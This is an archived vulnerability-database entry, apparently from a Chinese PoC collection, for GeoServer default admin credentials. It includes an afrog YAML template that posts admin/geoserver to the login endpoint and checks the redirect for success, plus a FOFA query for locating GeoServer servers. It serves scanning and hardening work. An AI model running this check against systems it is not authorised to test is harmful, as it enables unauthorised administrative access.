---
title: 'geoserver-default-login: Geoserver Default Admin Login'
cve: ''
severity: 高危
type: ''
vendor: geoserver
product: Geoserver
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/geoserver-default-login.yaml
biupoc_url: https://poc.biu.life/ti/YUD8ohiBFA7y6NMyGmpzsTvzjy0CbIMWLyWPRHtLxgPF-8hsoDADVi9Qs6ru8ibDyJ9g9dcei9gvRjv4ID9CugQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/geoserver/geoserver-default-login.yaml
- https://docs.geoserver.org/main/en/user/gettingstarted/web-admin-quickstart/
- https://docs.geocat.net/geoserver-enterprise/2023/setup/adminpassword/index.html
- https://gis.stackexchange.com/questions/103324/geoserver-password-forgotten
- https://www.youtube.com/watch?v=x7N7Jym_HHo
- https://docs.geoserver.org/main/en/user/webadmin/
- https://github.com/kartoza/docker-geoserver/issues/509
- https://www.geocat.net/docs/geoserver-enterprise/2020.5/productionenterprise/adminpassword.html
- https://discourse.osgeo.org/t/geoserver-users-changing-admin-user-and-password-in-docker-container/49522
- https://s4e.io/tools/geoserver-default-login-scanner
- https://github.com/rix4uni/custom-nuclei-templates/blob/main/geoserver-default-login.yaml
---

# geoserver-default-login: Geoserver Default Admin Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YUD8ohiBFA7y6NMyGmpzsTvzjy0CbIMWLyWPRHtLxgPF-8hsoDADVi9Qs6ru8ibDyJ9g9dcei9gvRjv4ID9CugQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Geoserver
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Geoserver default admin credentials were discovered.fofa: app="GeoServer"

## PoC

```yaml
id: geoserver-default-login

info:
  name: Geoserver Default Admin Login
  author: For3stCo1d
  severity: high
  verified: true
  description: |-
    Geoserver default admin credentials were discovered.
    fofa: app="GeoServer"
  reference:
    - http://geoserver.org/
  tags: geoserver,default-login
  created: 2023/06/14

rules:
  r0:
    request:
      method: POST
      path: /geoserver/j_spring_security_check
      body: username=admin&password=geoserver
    expression: |
      response.status == 302 &&
      response.headers["location"].contains("/geoserver/web") &&
      !response.headers["location"].contains("error=true")
    extractors:
      - type: word
        extractor:
          user: "admin"
          pass: "geoserver"
expression: r0()
```

独立文件：[`pocs/2025/2025_geoserver-default-login-geoserver-default-admin-login.yaml`](../../pocs/2025/2025_geoserver-default-login-geoserver-default-admin-login.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/geoserver-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/geoserver/geoserver-default-login.yaml
- https://docs.geoserver.org/main/en/user/gettingstarted/web-admin-quickstart/
- https://docs.geocat.net/geoserver-enterprise/2023/setup/adminpassword/index.html
- https://gis.stackexchange.com/questions/103324/geoserver-password-forgotten
- https://www.youtube.com/watch?v=x7N7Jym_HHo
- https://docs.geoserver.org/main/en/user/webadmin/
- https://github.com/kartoza/docker-geoserver/issues/509
- https://www.geocat.net/docs/geoserver-enterprise/2020.5/productionenterprise/adminpassword.html
- https://discourse.osgeo.org/t/geoserver-users-changing-admin-user-and-password-in-docker-container/49522
- https://s4e.io/tools/geoserver-default-login-scanner
- https://github.com/rix4uni/custom-nuclei-templates/blob/main/geoserver-default-login.yaml
